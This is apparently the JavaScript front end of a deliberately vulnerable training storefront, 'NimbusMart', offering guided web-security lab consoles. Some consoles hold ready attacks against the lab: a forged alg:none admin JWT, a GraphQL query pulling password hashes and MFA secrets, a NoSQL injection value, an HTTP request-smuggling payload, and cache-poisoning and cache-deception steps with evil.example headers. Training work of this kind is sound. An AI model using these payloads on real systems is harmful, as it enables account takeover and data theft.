/* NimbusMart training UI — vanilla JS, no build step. */
'use strict';

const appEl = document.getElementById('app');
const DIFF = { 1: 'Intermediate', 2: 'Advanced', 3: 'Expert', 4: 'Research' };
const ICONS = { 1: '🎧', 2: '⚖️', 3: '📷', 4: '⌨️' };
const AUTH_LABS = new Set(['idor-orders', 'mass-assignment-profile', 'logic-coupon-race']);

const state = {
  labs: [],
  token: localStorage.getItem('nm_token') || '',
  me: safeParse(localStorage.getItem('nm_me')),
  poll: null,
};

function safeParse(raw) {
  try { return raw ? JSON.parse(raw) : null; } catch { return null; }
}

function esc(value) {
  return String(value ?? '').replace(/[&<>"']/g, (c) => (
    { '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;', "'": '&#39;' }[c]
  ));
}

function val(id) { return document.getElementById(id).value; }
function money(cents) { return '$' + (Number(cents || 0) / 100).toFixed(2); }
function fmt(value) {
  if (value === undefined || value === null) return '';
  return typeof value === 'string' ? value : JSON.stringify(value, null, 2);
}
function el(tag, cls, text) {
  const n = document.createElement(tag);
  if (cls) n.className = cls;
  if (text !== undefined) n.textContent = text;
  return n;
}

let toastTimer = null;
function toast(message, isError = false) {
  const box = document.getElementById('toast');
  box.textContent = message;
  box.className = 'toast' + (isError ? ' err' : '');
  box.hidden = false;
  clearTimeout(toastTimer);
  toastTimer = setTimeout(() => { box.hidden = true; }, 4200);
}

async function request(method, path, opts = {}) {
  const headers = Object.assign({}, opts.headers || {});
  let payload = opts.rawBody;
  if (opts.body !== undefined) {
    headers['Content-Type'] = headers['Content-Type'] || 'application/json';
    payload = JSON.stringify(opts.body);
  }
  if (opts.token) headers.Authorization = 'Bearer ' + opts.token;

  const res = await fetch(path, { method, headers, body: payload });
  const text = await res.text();
  let data = text;
  try { data = text ? JSON.parse(text) : null; } catch { /* keep text */ }
  return { ok: res.ok, status: res.status, data, headers: res.headers };
}

function relay(payload) {
  return request('POST', '/api/ui/relay', { body: payload });
}

async function ensureLabs(force = false) {
  if (state.labs.length && !force) return state.labs;
  const r = await request('GET', '/api/labs');
  state.labs = r.data.labs || [];
  updateChrome();
  return state.labs;
}

function updateChrome() {
  const solved = state.labs.filter((l) => l.solved).length;
  document.getElementById('solved-pill').textContent =
    (state.labs.length || 31) + ' labs · ' + solved + ' solved';
  const identity = document.getElementById('identity');
  if (state.me) {
    identity.textContent = state.me.username;
    identity.classList.add('on');
  } else {
    identity.textContent = 'Sign in';
    identity.classList.remove('on');
  }
  document.querySelectorAll('#nav a[data-nav]').forEach((a) => {
    const key = a.dataset.nav;
    const hash = location.hash || '#/shop';
    a.classList.toggle('active',
      (key === 'shop' && (hash === '#/shop' || hash === '')) ||
      (key === 'labs' && hash.startsWith('#/lab')) ||
      (key === 'account' && hash.startsWith('#/account')));
  });
}

/* ------------------------------------------------------------------ output -- */
function showResult(label, r, opts = {}) {
  const out = document.getElementById('c-out');
  out.hidden = false;
  const status = r && r.status !== undefined ? ' · HTTP ' + r.status : '';
  let content = r && r.data !== undefined ? r.data : r;
  if (opts.bodyOnly && content && content.body !== undefined) content = content.body;
  if (opts.parseJson && typeof content === 'string') {
    try { content = JSON.parse(content); } catch { /* keep */ }
  }
  out.innerHTML =
    '<div class="output-head"><span class="' + (r && r.ok ? 'ok' : 'bad') + '">' +
    esc(label + status) + '</span><span>' + new Date().toLocaleTimeString() +
    '</span></div><pre>' + esc(fmt(content)) + '</pre>';
}

function showRaw(label, text, ok = true) {
  const out = document.getElementById('c-out');
  out.hidden = false;
  out.innerHTML =
    '<div class="output-head"><span class="' + (ok ? 'ok' : 'bad') + '">' +
    esc(label) + '</span><span>' + new Date().toLocaleTimeString() +
    '</span></div><pre>' + esc(text) + '</pre>';
}

function consoleFrame(title, sub, body, extraNote = '') {
  return '<div class="console-head"><div><div class="console-title">' + esc(title) +
    '</div><div class="console-sub">' + esc(sub) + '</div></div>' +
    '<span class="badge domain">interactive</span></div>' +
    '<div class="console-body">' + extraNote + body + '</div>' +
    '<pre class="output" id="c-out" hidden></pre>';
}

function authBanner(slug) {
  if (!AUTH_LABS.has(slug) || state.token) return '';
  return '<div class="console-note auth">This lab needs a session. ' +
    '<a href="#/account">Sign in</a> first (try <code>alice</code> / <code>password1</code>) — ' +
    'the token is then attached automatically.</div>';
}

function note(text, kind = '') {
  return '<div class="console-note ' + kind + '">' + text + '</div>';
}

function field(label, id, value = '', type = 'text', placeholder = '', help = '') {
  return '<div class="field"><label for="' + id + '">' + esc(label) + '</label>' +
    '<input type="' + type + '" id="' + id + '" value="' + esc(value) + '" placeholder="' +
    esc(placeholder) + '" autocomplete="off" />' +
    (help ? '<span class="help">' + help + '</span>' : '') + '</div>';
}

function textarea(label, id, value = '', rows = 6, help = '') {
  return '<div class="field"><label for="' + id + '">' + esc(label) + '</label>' +
    '<textarea id="' + id + '" rows="' + rows + '">' + esc(value) + '</textarea>' +
    (help ? '<span class="help">' + help + '</span>' : '') + '</div>';
}

/* -------------------------------------------------------------------- shop -- */
function productCard(p) {
  return '<article class="product"><div class="product-art">' + (ICONS[p.id] || '📦') +
    '</div><div class="product-body"><div class="product-name">' + esc(p.name) + '</div>' +
    '<div class="small muted">Nimbus certified · free returns</div>' +
    '<div class="product-meta"><span class="price">' + money(p.price_cents) + '</span>' +
    '<span class="stock">' + (p.stock > 0 ? p.stock + ' in stock' : 'out of stock') + '</span></div>' +
    '<a class="btn tiny" href="#/lab/stored-xss-reviews?product=' + p.id + '">Reviews →</a>' +
    '</div></article>';
}

async function viewShop() {
  await ensureLabs();
  const r = await request('GET', '/api/storefront/products');
  const products = (r.data && r.data.products) || [];
  appEl.innerHTML =
    '<section class="hero"><div>' +
    '<p class="eyebrow">NimbusMart · graduate security program</p>' +
    '<h1>Shop smarter.<br /><span>Break things safely.</span></h1>' +
    '<p>A realistic storefront wired to a deliberately vulnerable API. Sign in, browse orders, ' +
    'and work through 31 guided labs — each with a live console, progressive hints and server-side solve detection.</p>' +
    '<div class="hero-actions"><a class="btn primary" href="#/labs">Explore the labs</a>' +
    '<a class="btn ghost" href="#/account">Sign in as a customer</a></div></div>' +
    '<div class="hero-side">' +
    '<div class="hero-stat"><span>Guided labs</span><b>' + (state.labs.length || 31) + '</b></div>' +
    '<div class="hero-stat"><span>OWASP categories</span><b>10</b></div>' +
    '<div class="hero-stat"><span>Solved</span><b>' + state.labs.filter((l) => l.solved).length + '</b></div>' +
    '<div class="hero-stat"><span>Environment</span><b style="color:var(--accent)">isolated</b></div>' +
    '</div></section>' +
    '<div class="page-head"><div><h2>Featured products</h2>' +
    '<p class="mt-1">Everything a smart home needs. Product reviews are powered by the ' +
    '<a href="#/lab/stored-xss-reviews">stored-XSS lab</a>.</p></div>' +
    '<a class="btn ghost" href="#/labs">All labs →</a></div>' +
    '<div class="grid products">' +
    (products.length ? products.map(productCard).join('') : '<p class="muted">Loading catalogue…</p>') +
    '</div>';
}

/* -------------------------------------------------------------------- labs -- */
function labCard(lab) {
  return '<article class="lab-card ' + (lab.solved ? 'solved' : '') + '">' +
    '<div class="lab-card-top"><h3>' + esc(lab.title) + '</h3>' +
    (lab.solved ? '<span class="badge solved">solved</span>' : '') + '</div>' +
    '<div class="badges"><span class="badge domain">' + esc(lab.domain) + '</span>' +
    '<span class="badge d' + lab.difficulty + '">' + DIFF[lab.difficulty] + '</span></div>' +
    '<p>' + esc(lab.owasp && lab.owasp.length ? lab.owasp[0] : 'Hands-on lab') + '</p>' +
    '<div class="lab-card-footer"><span class="slug">' + esc(lab.slug) + '</span>' +
    '<a class="btn tiny" href="#/lab/' + encodeURIComponent(lab.slug) + '">Open lab →</a></div>' +
    '</article>';
}

function renderLabCards() {
  const grid = document.getElementById('lab-grid');
  if (!grid) return;
  const q = (document.getElementById('lab-search').value || '').toLowerCase();
  const diff = Number(document.getElementById('lab-diff').value || 0);
  const list = state.labs.filter((l) => {
    const hay = (l.title + ' ' + l.domain + ' ' + l.slug).toLowerCase();
    return hay.includes(q) && (!diff || l.difficulty === diff);
  });
  grid.innerHTML = list.length
    ? list.map(labCard).join('')
    : '<p class="muted">No labs match that filter.</p>';
}

async function viewLabs() {
  await ensureLabs();
  appEl.innerHTML =
    '<div class="page-head"><div><p class="eyebrow">Catalogue</p><h1>Labs</h1>' +
    '<p>Every card opens a workspace with the brief, hints and a live console. ' +
    'Solve state is detected server-side — no self-reporting.</p></div></div>' +
    '<div class="toolbar"><input class="search" id="lab-search" placeholder="Search title, domain or slug…" />' +
    '<div class="chipset" id="lab-diffs">' +
    '<button class="chip on" data-diff="0">All</button>' +
    '<button class="chip" data-diff="1">Intermediate</button>' +
    '<button class="chip" data-diff="2">Advanced</button>' +
    '<button class="chip" data-diff="3">Expert</button>' +
    '<button class="chip" data-diff="4">Research</button>' +
    '</div><button class="btn ghost tiny" id="reset-all">Reset all labs</button></div>' +
    '<input type="hidden" id="lab-diff" value="0" />' +
    '<div class="grid labs-grid" id="lab-grid"></div>';

  document.getElementById('lab-search').addEventListener('input', renderLabCards);
  document.getElementById('lab-diffs').addEventListener('click', (e) => {
    const chip = e.target.closest('[data-diff]');
    if (!chip) return;
    document.querySelectorAll('#lab-diffs .chip').forEach((c) => c.classList.remove('on'));
    chip.classList.add('on');
    document.getElementById('lab-diff').value = chip.dataset.diff;
    renderLabCards();
  });
  document.getElementById('reset-all').addEventListener('click', async () => {
    await request('POST', '/api/labs/reset-all');
    toast('All enabled labs reset.');
    await ensureLabs(true);
    renderLabCards();
  });
  renderLabCards();
}

/* --------------------------------------------------------------------- lab -- */
function briefHtml(lab) {
  return '<aside class="panel brief">' +
    '<h2>' + esc(lab.title) + '</h2>' +
    '<div class="badges mt-1"><span class="badge domain">' + esc(lab.domain) + '</span>' +
    '<span class="badge d' + lab.difficulty + '">' + DIFF[lab.difficulty] + '</span></div>' +
    '<p class="scenario">' + esc(lab.scenario) + '</p>' +
    '<div class="kv"><div class="k">Objective</div><div class="v">' + esc(lab.objective) + '</div></div>' +
    '<div class="kv"><div class="k">Starting point</div><div class="v"><code>' + esc(lab.starting_point) + '</code></div></div>' +
    '<div class="kv"><div class="k">Success condition</div><div class="v">' + esc(lab.success_condition) + '</div></div>' +
    '<div class="kv"><div class="k">Hints</div><div class="hints" id="hints">' +
    lab.hints.map((h) => '<button class="btn ghost tiny hint-btn" data-hint="' + h.order + '">Reveal hint ' + h.order + '</button>').join('') +
    '</div></div>' +
    '<details class="refs"><summary>Why it works &amp; how to fix it</summary>' +
    '<p>' + esc(lab.explanation) + '</p><p><b>Fix:</b> ' + esc(lab.remediation) + '</p>' +
    (lab.references || []).map((u) => '<a href="' + esc(u) + '" target="_blank" rel="noreferrer">' + esc(u) + '</a>').join('') +
    '</details>' +
    '</aside>';
}

async function viewLab(slug, params) {
  const r = await request('GET', '/api/labs/' + encodeURIComponent(slug));
  if (!r.ok) {
    appEl.innerHTML = '<div class="page-head"><h1>Lab not found</h1></div><a class="btn" href="#/labs">Back to labs</a>';
    return;
  }
  const lab = r.data;
  appEl.innerHTML =
    '<div class="crumbs"><a href="#/labs">Labs</a><span>/</span><span>' + esc(lab.domain) + '</span></div>' +
    '<div class="page-head"><div><p class="eyebrow">' + esc(lab.domain) + '</p>' +
    '<h1>' + esc(lab.title) + '</h1></div>' +
    '<div class="btn-row"><span id="lab-status"></span>' +
    '<button class="btn ghost" id="lab-reset">Reset lab</button></div></div>' +
    '<div class="workspace">' + briefHtml(lab) +
    '<section class="panel console" id="console-panel"></section></div>';

  document.getElementById('lab-reset').addEventListener('click', async () => {
    await request('POST', '/api/labs/' + encodeURIComponent(slug) + '/reset');
    toast('Lab reset to pristine state.');
    await refreshStatus(slug);
    await ensureLabs(true);
  });

  document.getElementById('hints').addEventListener('click', async (e) => {
    const btn = e.target.closest('[data-hint]');
    if (!btn) return;
    const order = btn.dataset.hint;
    btn.disabled = true;
    const hr = await request('GET', '/api/labs/' + encodeURIComponent(slug) + '/hint/' + order);
    const p = el('p', 'hint-text', hr.data.text || 'No such hint');
    btn.replaceWith(p);
  });

  buildConsole(slug, lab, params);
  refreshStatus(slug);
  clearInterval(state.poll);
  state.poll = setInterval(() => refreshStatus(slug), 3000);
}

async function refreshStatus(slug) {
  const box = document.getElementById('lab-status');
  if (!box) return;
  const r = await request('GET', '/api/labs/' + encodeURIComponent(slug) + '/status');
  if (r.data && r.data.solved) {
    box.innerHTML = '<span class="badge solved">solved ✓</span>';
  } else {
    box.innerHTML = '<span class="badge" style="color:var(--muted)">in progress</span>';
  }
}

/* -------------------------------------------------------------- account ---- */
async function viewAccount() {
  if (!state.me) {
    appEl.innerHTML =
      '<div class="page-head"><div><p class="eyebrow">Customer area</p><h1>Sign in</h1>' +
      '<p>Use one of the seeded NimbusMart accounts. The session token is a normal JWT and is ' +
      'attached automatically to labs that need an identity.</p></div></div>' +
      '<div class="account-grid"><section class="panel account-card">' +
      '<h2>Welcome back</h2><p class="small muted">Sign in to see your orders and unlock authenticated labs.</p>' +
      '<form id="login-form" class="mt-2">' +
      field('Username', 'login-user', '', 'text', 'alice') +
      field('Password', 'login-pass', '', 'password', 'password1') +
      '<button class="btn primary" type="submit">Sign in</button>' +
      '</form><div class="demo-accounts"><div class="small muted">Demo accounts</div>' +
      demoRow('alice', 'password1') + demoRow('bob', 'hunter2') + demoRow('carol', 'qwerty') +
      '</div></section>' +
      '<section class="panel account-card"><h2>Why sign in?</h2>' +
      '<p class="small muted">Three labs require a bearer token: IDOR order access, mass assignment ' +
      'and the coupon race. Signing in here gives the consoles that token.</p>' +
      '<div class="sep"></div><h3>Want the vulnerable login instead?</h3>' +
      '<p class="small muted">That is its own lab. <a href="#/lab/sqli-login-bypass">Open SQL injection →</a></p>' +
      '</section></div>';

    document.getElementById('login-form').addEventListener('submit', async (e) => {
      e.preventDefault();
      await doLogin(val('login-user'), val('login-pass'));
    });
    document.querySelectorAll('[data-demo]').forEach((b) => {
      b.addEventListener('click', () => {
        document.getElementById('login-user').value = b.dataset.demo;
        document.getElementById('login-pass').value = b.dataset.pass;
      });
    });
    return;
  }

  const ordersRes = await request('GET', '/api/storefront/orders', { token: state.token });
  if (ordersRes.status === 401) { logout(); return; }
  const orders = (ordersRes.data && ordersRes.data.orders) || [];
  appEl.innerHTML =
    '<div class="page-head"><div><p class="eyebrow">Customer area</p><h1>Account</h1></div>' +
    '<button class="btn ghost" id="logout">Sign out</button></div>' +
    '<div class="account-grid"><section class="panel account-card">' +
    '<div class="identity-box"><div class="avatar">' + esc(state.me.username.slice(0, 1).toUpperCase()) + '</div>' +
    '<div><div style="font-weight:700">' + esc(state.me.username) + '</div>' +
    '<div class="small muted">' + esc(state.me.role) + ' · tenant ' + esc(state.me.tenant) + '</div></div></div>' +
    '<div class="kv"><div class="k">User id</div><div class="v"><code>' + esc(state.me.uid) + '</code></div></div>' +
    '<div class="kv"><div class="k">Session</div><div class="v"><code class="tiny">' +
    esc(state.token.slice(0, 28)) + '…</code></div></div>' +
    '<div class="sep"></div><p class="small muted">Authenticated labs now have a token:</p>' +
    '<div class="btn-row"><a class="btn tiny" href="#/lab/idor-orders">IDOR orders</a>' +
    '<a class="btn tiny" href="#/lab/mass-assignment-profile">Mass assignment</a>' +
    '<a class="btn tiny" href="#/lab/logic-coupon-race">Coupon race</a></div>' +
    '</section><section class="panel account-card"><h2>Your orders</h2>' +
    '<p class="small muted">This page uses the safe, scoped endpoint. The IDOR lab exposes the ' +
    'unscoped one.</p><div class="orders">' +
    (orders.length ? orders.map((o) =>
      '<div class="order"><span class="order-id">#' + esc(o.id) + '</span>' +
      '<div><div>' + esc(o.ship_to) + '</div><small>' + esc(o.created_at || '') + '</small></div>' +
      '<div class="center"><div class="price">' + money(o.total_cents) + '</div>' +
      '<span class="status-tag">' + esc(o.status) + '</span></div></div>').join('')
      : '<p class="muted">No orders yet — reset the IDOR lab to reseed order data.</p>') +
    '</div></section></div>';

  document.getElementById('logout').addEventListener('click', logout);
}

function demoRow(user, pass) {
  return '<div class="demo-row"><code>' + user + ' / ' + pass + '</code>' +
    '<button class="btn tiny" data-demo="' + user + '" data-pass="' + pass + '">Use</button></div>';
}

async function doLogin(username, password) {
  const r = await request('POST', '/api/auth/login', { body: { username, password } });
  if (!r.ok) { toast('Sign-in failed: ' + (r.data.detail || 'bad credentials'), true); return; }
  state.token = r.data.access_token;
  state.me = r.data.identity;
  localStorage.setItem('nm_token', state.token);
  localStorage.setItem('nm_me', JSON.stringify(state.me));
  toast('Signed in as ' + state.me.username);
  updateChrome();
  route();
}

function logout() {
  state.token = '';
  state.me = null;
  localStorage.removeItem('nm_token');
  localStorage.removeItem('nm_me');
  updateChrome();
  location.hash = '#/account';
  route();
}

/* ---------------------------------------------------------------- consoles -- */
function buildConsole(slug, lab, params) {
  const panel = document.getElementById('console-panel');
  const consoles = {
    'sqli-login-bypass': () => ({
      html: consoleFrame('Legacy storefront sign-in', 'POST /lab/sqli-login-bypass/login',
        '<form id="c-form">' + field('Username', 'c-user', 'admin') +
        field('Password', 'c-pass', '', 'password', 'try anything') +
        '<button class="btn primary" type="submit">Sign in</button></form>'),
      wire: () => {
        document.getElementById('c-form').onsubmit = async (e) => {
          e.preventDefault();
          showResult('sign-in', await request('POST', '/lab/sqli-login-bypass/login', {
            body: { username: val('c-user'), password: val('c-pass') },
          }));
        };
      },
    }),

    'nosqli-login': () => ({
      html: consoleFrame('Document-store sign-in', 'POST /lab/nosqli-login/login',
        '<form id="c-form">' + field('Username', 'c-user', 'admin') +
        field('Password', 'c-pass', '', 'text', 'password or {"$ne": null}', 'If the value looks like JSON it is sent as an object.') +
        '<button class="btn primary" type="submit">Sign in</button></form>'),
      wire: () => {
        document.getElementById('c-form').onsubmit = async (e) => {
          e.preventDefault();
          const raw = val('c-pass').trim();
          let password = raw;
          if (raw.startsWith('{') || raw.startsWith('[')) {
            try { password = JSON.parse(raw); } catch { /* send as string */ }
          }
          showResult('sign-in', await request('POST', '/lab/nosqli-login/login', {
            body: { username: val('c-user'), password },
          }));
        };
      },
    }),

    'idor-orders': () => ({
      html: consoleFrame('Order lookup', 'GET /lab/idor-orders/orders/{order_id}',
        authBanner(slug) + '<form id="c-form">' +
        field('Order id', 'c-id', '1', 'number', '1') +
        '<button class="btn primary" type="submit">Load order</button></form>' +
        note('Your own orders are listed on the <a href="#/account">account page</a>. This API accepts any id.') ),
      wire: () => {
        document.getElementById('c-form').onsubmit = async (e) => {
          e.preventDefault();
          const id = val('c-id');
          showResult('order ' + id, await request('GET', '/lab/idor-orders/orders/' + encodeURIComponent(id), { token: state.token }));
        };
      },
    }),

    'jwt-alg-none': () => ({
      html: consoleFrame('Admin API', 'GET /lab/jwt-alg-none/admin',
        '<form id="c-form">' +
        textarea('Bearer token', 'c-token', state.token, 4) +
        '<div class="form-actions"><button class="btn ghost" type="button" id="forge">Forge alg:none admin token</button>' +
        '<button class="btn primary" type="submit">GET /admin</button></div></form>'),
      wire: () => {
        document.getElementById('forge').onclick = () => {
          const b64 = (obj) => btoa(JSON.stringify(obj)).replace(/=+$/, '').replace(/\+/g, '-').replace(/\//g, '_');
          const token = b64({ alg: 'none', typ: 'JWT' }) + '.' + b64({ role: 'admin', sub: 'attacker' }) + '.';
          document.getElementById('c-token').value = token;
          showRaw('forged token', token);
        };
        document.getElementById('c-form').onsubmit = async (e) => {
          e.preventDefault();
          const token = val('c-token').trim();
          showResult('admin', await request('GET', '/lab/jwt-alg-none/admin', {
            headers: { Authorization: 'Bearer ' + token },
          }));
        };
      },
    }),

    'ssrf-webhook': () => ({
      html: consoleFrame('Webhook tester', 'POST /lab/ssrf-webhook/test',
        '<form id="c-form">' +
        field('Webhook URL', 'c-url', '', 'text', 'https://example.com/hook') +
        '<button class="btn primary" type="submit">Test connection</button></form>'),
      wire: () => {
        document.getElementById('c-form').onsubmit = async (e) => {
          e.preventDefault();
          showResult('webhook', await request('POST', '/lab/ssrf-webhook/test', { body: { url: val('c-url') } }));
        };
      },
    }),

    'cmdi-report-export': () => ({
      html: consoleFrame('Report exporter', 'POST /lab/cmdi-report-export/export',
        '<form id="c-form">' + field('Report name', 'c-name', 'q3', 'text', 'q3') +
        '<button class="btn primary" type="submit">Export report</button></form>'),
      wire: () => {
        document.getElementById('c-form').onsubmit = async (e) => {
          e.preventDefault();
          showResult('export', await request('POST', '/lab/cmdi-report-export/export', { body: { report_name: val('c-name') } }));
        };
      },
    }),

    'stored-xss-reviews': () => {
      const pid = params && params.get('product') ? Number(params.get('product')) : 1;
      return {
        html: consoleFrame('Product reviews', 'POST /lab/stored-xss-reviews/review',
          note('The rendered product page executes stored markup. Opening it in a new tab is the intended lab behaviour.', 'warn') +
          '<form id="c-form"><div class="form-row">' +
          '<div class="field"><label>Product</label><select id="c-pid">' +
          [1, 2, 3, 4].map((n) => '<option value="' + n + '"' + (n === pid ? ' selected' : '') + '>' + n + ' — ' +
            ['Wireless Earbuds', 'Smart Scale', '4K Webcam', 'Mechanical Keyboard'][n - 1] + '</option>').join('') +
          '</select></div>' + field('Author', 'c-author', 'shopper') + '</div>' +
          textarea('Review body', 'c-body', 'Great product, works as advertised.', 5) +
          '<div class="form-actions"><button class="btn primary" type="submit">Post review</button>' +
          '<button class="btn ghost" type="button" id="post-filtered">Post via filtered endpoint</button>' +
          '<button class="btn ghost" type="button" id="open-page">Open rendered page ↗</button></div></form>'),
        wire: () => {
          const post = async (path) => {
            const body = { product_id: Number(val('c-pid')), author: val('c-author'), body: val('c-body') };
            showResult('review', await request('POST', path, { body }));
          };
          document.getElementById('c-form').onsubmit = (e) => { e.preventDefault(); post('/lab/stored-xss-reviews/review'); };
          document.getElementById('post-filtered').onclick = () => post('/lab/stored-xss-reviews/review_filtered');
          document.getElementById('open-page').onclick = () =>
            window.open('/lab/stored-xss-reviews/render/' + val('c-pid'), '_blank', 'noopener');
        },
      };
    },

    'ssti-notifications': () => ({
      html: consoleFrame('Notification preview', 'POST /lab/ssti-notifications/preview',
        '<form id="c-form">' +
        textarea('Template', 'c-tpl', 'Hello {{ store.name }}!', 5) +
        '<div class="form-actions"><button class="btn ghost" type="button" id="probe">{{7*7}}</button>' +
        '<button class="btn primary" type="submit">Preview</button></div></form>'),
      wire: () => {
        document.getElementById('probe').onclick = () => {
          document.getElementById('c-tpl').value = '{{7*7}}';
        };
        document.getElementById('c-form').onsubmit = async (e) => {
          e.preventDefault();
          showResult('preview', await request('POST', '/lab/ssti-notifications/preview', { body: { template: val('c-tpl') } }));
        };
      },
    }),

    'xxe-invoice-import': () => ({
      html: consoleFrame('Invoice importer', 'POST /lab/xxe-invoice-import/import (text/xml)',
        '<form id="c-form">' +
        textarea('XML document', 'c-xml', '<?xml version="1.0"?>\n<invoice>\n  <note>INV-1042</note>\n</invoice>', 8) +
        '<button class="btn primary" type="submit">Parse invoice</button></form>'),
      wire: () => {
        document.getElementById('c-form').onsubmit = async (e) => {
          e.preventDefault();
          showResult('import', await request('POST', '/lab/xxe-invoice-import/import', {
            rawBody: val('c-xml'), headers: { 'Content-Type': 'application/xml' },
          }));
        };
      },
    }),

    'mass-assignment-profile': () => ({
      html: consoleFrame('Edit profile', 'PATCH /lab/mass-assignment-profile/profile',
        authBanner(slug) + '<form id="c-form"><div class="form-row">' +
        field('Display name', 'c-uname', 'alice') + field('Email', 'c-email', 'alice@nimbusmart.test') +
        '</div>' + textarea('Additional JSON fields', 'c-extra', '{}', 3,
          'The real form only sends name + email. The API binds whatever it receives.') +
        '<button class="btn primary" type="submit">Update profile</button></form>'),
      wire: () => {
        document.getElementById('c-form').onsubmit = async (e) => {
          e.preventDefault();
          let extra = {};
          try { extra = JSON.parse(val('c-extra') || '{}'); } catch { toast('Extra fields must be valid JSON', true); return; }
          const body = Object.assign({ username: val('c-uname'), email: val('c-email') }, extra);
          showResult('profile', await request('PATCH', '/lab/mass-assignment-profile/profile', { body, token: state.token }));
        };
      },
    }),

    'graphql-api': () => ({
      html: consoleFrame('GraphQL playground', 'POST /lab/graphql-api/graphql',
        '<form id="c-form">' +
        textarea('Query', 'c-query', '{\n  users {\n    username\n  }\n}', 8) +
        '<div class="form-actions"><button class="btn ghost" type="button" id="q-intro">Introspection</button>' +
        '<button class="btn ghost" type="button" id="q-users">Users + secrets</button>' +
        '<button class="btn primary" type="submit">Run query</button></div></form>'),
      wire: () => {
        document.getElementById('q-intro').onclick = () => {
          document.getElementById('c-query').value = '{\n  __schema {\n    types {\n      name\n    }\n  }\n}';
        };
        document.getElementById('q-users').onclick = () => {
          document.getElementById('c-query').value = '{\n  users {\n    username\n    passwordHash\n    mfaSecret\n  }\n}';
        };
        document.getElementById('c-form').onsubmit = async (e) => {
          e.preventDefault();
          showResult('graphql', await request('POST', '/lab/graphql-api/graphql', { body: { query: val('c-query') } }));
        };
      },
    }),

    'cors-origin-reflection': () => ({
      html: consoleFrame('Account API (cross-origin)', 'GET /lab/cors-origin-reflection/account',
        note('A browser will not let the page choose an arbitrary <code>Origin</code>, so this console ' +
          'relays the request with <code>Origin: https://evil.example</code> and shows the CORS headers.') +
        '<button class="btn primary" id="cors-run">Send cross-origin read</button>'),
      wire: () => {
        document.getElementById('cors-run').onclick = async () => {
          const r = await relay({
            url: 'http://proxy/lab/cors-origin-reflection/account',
            method: 'GET',
            headers: { Origin: 'https://evil.example' },
          });
          const d = r.data || {};
          const h = d.headers || {};
          const acao = h['access-control-allow-origin'] || '(none)';
          const acac = h['access-control-allow-credentials'] || '(none)';
          showRaw('HTTP ' + d.status + ' · ACAO: ' + acao + ' · credentials: ' + acac,
            d.body || '', r.ok);
        };
      },
    }),

    'host-header-reset': () => ({
      html: consoleFrame('Forgot password', 'POST /lab/host-header-reset/reset',
        note('Browsers cannot set <code>Host</code>, so this console relays the request server-side. ' +
          'Everything else is a normal form submission.') +
        '<form id="c-form">' + field('Username', 'c-user', 'alice') +
        field('Host header', 'c-host', '', 'text', 'attacker.example') +
        '<button class="btn primary" type="submit">Send reset request</button></form>'),
      wire: () => {
        document.getElementById('c-form').onsubmit = async (e) => {
          e.preventDefault();
          const r = await relay({
            url: 'http://proxy/lab/host-header-reset/reset',
            method: 'POST',
            headers: { Host: val('c-host'), 'Content-Type': 'application/json' },
            body: JSON.stringify({ username: val('c-user') }),
          });
          showResult('relay', r, { bodyOnly: true, parseJson: true });
        };
      },
    }),

    'http-request-smuggling-clte': () => ({
      html: consoleFrame('Raw HTTP console', 'smuggling front-end · 127.0.0.1:9000',
        note('This surface runs outside the Python backend; solve state is verified out-of-band.') +
        note('Sent over a raw socket. The front-end frames by Content-Length, the origin by ' +
          'Transfer-Encoding. Convert line endings, then collect the queued response with a follow-up.') +
        '<form id="c-form">' +
        textarea('Raw request', 'c-raw',
          'POST / HTTP/1.1\nHost: lab\nContent-Length: 4\nTransfer-Encoding: chunked\n\n0\n\n', 9) +
        '<div class="form-actions"><button class="btn ghost" type="button" id="load-ref">Load reference attack</button>' +
        '<button class="btn primary" type="submit">Send attack</button>' +
        '<button class="btn ghost" type="button" id="follow-up">Send follow-up GET /</button></div></form>'),
      wire: () => {
        document.getElementById('load-ref').onclick = () => {
          const smuggled = '0\r\n\r\nGET /admin HTTP/1.1\r\nHost: lab\r\n\r\n';
          const attack = 'POST / HTTP/1.1\nHost: lab\nContent-Length: ' + smuggled.length +
            '\nTransfer-Encoding: chunked\n\n' + smuggled;
          document.getElementById('c-raw').value = attack;
        };
        const sendRaw = async (text) => {
          const r = await relay({ url: 'http://desync:9000/', raw: true, body: text.replace(/\r?\n/g, '\r\n') });
          showRaw('raw response', (r.data && r.data.raw) || fmt(r.data), r.ok);
        };
        document.getElementById('c-form').onsubmit = (e) => { e.preventDefault(); sendRaw(val('c-raw')); };
        document.getElementById('follow-up').onclick = () =>
          sendRaw('GET / HTTP/1.1\r\nHost: lab\r\nConnection: close\r\n\r\n');
      },
    }),

    'web-cache-poisoning': () => ({
      html: consoleFrame('Caching proxy', 'caching proxy · 127.0.0.1:9010',
        note('This surface runs outside the Python backend; solve state is verified out-of-band.') +
        note('The proxy keys on path only. Prime the cache with an unkeyed header, then fetch like a victim.') +
        '<form id="c-form">' + field('X-Forwarded-Host', 'c-host', 'evil.example') +
        '<div class="form-actions"><button class="btn primary" type="submit">1. Poison cache</button>' +
        '<button class="btn ghost" type="button" id="victim">2. Fetch as victim</button></div></form>'),
      wire: () => {
        const fetchCache = async (headers, label) => {
          const r = await relay({ url: 'http://desync:9010/', method: 'GET', headers });
          showResult(label, r, { bodyOnly: true });
        };
        const resetCache = () => relay({ url: 'http://desync:9010/__reset', method: 'GET' });
        document.getElementById('c-form').onsubmit = async (e) => {
          e.preventDefault();
          await resetCache();
          await fetchCache({ 'X-Forwarded-Host': val('c-host') }, 'poison request');
        };
        document.getElementById('victim').onclick = () => fetchCache({}, 'victim request');
      },
    }),

    'web-cache-deception': () => ({
      html: consoleFrame('Private page cache', 'caching proxy · 127.0.0.1:9010',
        note('This surface runs outside the Python backend; solve state is verified out-of-band.') +
        note('A logged-in victim opens a static-looking account URL; the cache then serves it to anyone.') +
        '<form id="c-form"><div class="form-row">' +
        field('Path', 'c-path', '/account/profile.css') +
        field('Victim cookie', 'c-cookie', 'session=victim-token') + '</div>' +
        '<div class="form-actions"><button class="btn primary" type="submit">1. Victim visits</button>' +
        '<button class="btn ghost" type="button" id="attacker">2. Attacker fetches</button></div></form>'),
      wire: () => {
        const fetchPath = async (headers, label) => {
          const r = await relay({
            url: 'http://desync:9010' + val('c-path'), method: 'GET', headers,
          });
          showResult(label, r, { bodyOnly: true });
        };
        const resetCache = () => relay({ url: 'http://desync:9010/__reset', method: 'GET' });
        document.getElementById('c-form').onsubmit = async (e) => {
          e.preventDefault();
          await resetCache();
          await fetchPath({ Cookie: val('c-cookie') }, 'victim request');
        };
